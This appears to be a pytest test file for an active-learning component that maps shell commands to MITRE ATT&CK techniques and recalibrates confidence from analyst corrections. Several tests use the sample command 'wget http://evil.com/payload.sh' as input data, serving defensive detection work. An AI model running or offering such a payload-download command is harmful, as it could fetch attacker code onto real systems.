"""
Tests for the Active Learning module.
"""

import pytest
import json
from unittest.mock import MagicMock
from mitre_auto_mapper.active_learner import ActiveLearner, FeedbackEntry


class TestActiveLearner:
    """Test cases for ActiveLearner."""

    @pytest.fixture
    def mock_classifier(self):
        classifier = MagicMock()
        classifier.techniques = {}
        return classifier

    @pytest.fixture
    def learner(self, mock_classifier, tmp_path):
        db_path = tmp_path / "feedback_db.json"
        return ActiveLearner(
            classifier=mock_classifier,
            feedback_db_path=str(db_path),
            confidence_threshold=0.75,
            min_feedback_before_retrain=3
        )

    def test_should_request_feedback_low_confidence(self, learner):
        """Test feedback request for low confidence predictions."""
        mapping = MagicMock()
        mapping.technique_id = "T1105"
        mapping.confidence = 0.5

        assert learner.should_request_feedback(mapping) is True

    def test_should_not_request_feedback_high_confidence(self, learner):
        """Test no feedback request for high confidence predictions."""
        mapping = MagicMock()
        mapping.technique_id = "T1105"
        mapping.confidence = 0.9

        # With no historical data, high confidence should not trigger
        assert learner.should_request_feedback(mapping) is False

    def test_add_feedback(self, learner):
        """Test adding feedback entry."""
        entry = learner.add_feedback(
            command="wget http://evil.com/payload.sh",
            context={"cwd": "/tmp"},
            predicted_technique="T1105",
            predicted_confidence=0.8,
            human_correction="T1105",
            analyst_id="analyst_01",
            notes="Correct prediction"
        )

        assert isinstance(entry, FeedbackEntry)
        assert entry.predicted_technique == "T1105"
        assert entry.human_correction == "T1105"
        assert len(learner.feedback_history) == 1

    def test_correction_stats_update(self, learner):
        """Test correction statistics are updated."""
        learner.add_feedback(
            command="wget http://evil.com/payload.sh",
            context={},
            predicted_technique="T1105",
            predicted_confidence=0.8,
            human_correction="T1105"
        )

        stats = learner.correction_stats["T1105"]
        assert stats["total_predictions"] == 1
        assert stats["correct_predictions"] == 1
        assert stats["accuracy"] == 1.0

    def test_correction_stats_with_wrong_prediction(self, learner):
        """Test stats when prediction is wrong."""
        learner.add_feedback(
            command="wget http://evil.com/payload.sh",
            context={},
            predicted_technique="T1105",
            predicted_confidence=0.8,
            human_correction="T1071.001"
        )

        stats = learner.correction_stats["T1105"]
        assert stats["total_predictions"] == 1
        assert stats["correct_predictions"] == 0
        assert stats["accuracy"] == 0.0
        assert "T1071.001" in stats["common_corrections"]

    def test_confidence_calibration(self, learner):
        """Test confidence calibration based on historical accuracy."""
        # Add multiple feedback entries for T1105 with poor accuracy
        for _ in range(5):
            learner.add_feedback(
                command="test",
                context={},
                predicted_technique="T1105",
                predicted_confidence=0.9,
                human_correction="T1071.001"
            )

        calibrated = learner.calibrate_confidence("T1105", 0.9)
        # Should be lower than original due to poor historical accuracy
        assert calibrated < 0.9

    def test_get_correction_summary(self, learner):
        """Test correction summary generation."""
        learner.add_feedback(
            command="test1",
            context={},
            predicted_technique="T1105",
            predicted_confidence=0.8,
            human_correction="T1105"
        )
        learner.add_feedback(
            command="test2",
            context={},
            predicted_technique="T1105",
            predicted_confidence=0.8,
            human_correction="T1071.001"
        )

        summary = learner.get_correction_summary()
        assert summary["total_feedback"] == 2
        assert summary["overall_accuracy"] == 0.5
        assert len(summary["top_confusions"]) > 0

    def test_feedback_persistence(self, mock_classifier, tmp_path):
        """Test feedback is saved and loaded from disk."""
        db_path = tmp_path / "feedback_db.json"

        learner1 = ActiveLearner(
            classifier=mock_classifier,
            feedback_db_path=str(db_path)
        )
        learner1.add_feedback(
            command="test",
            context={},
            predicted_technique="T1105",
            predicted_confidence=0.8,
            human_correction="T1105"
        )

        # Create new learner instance - should load existing feedback
        learner2 = ActiveLearner(
            classifier=mock_classifier,
            feedback_db_path=str(db_path)
        )

        assert len(learner2.feedback_history) == 1
        assert learner2.feedback_history[0].predicted_technique == "T1105"
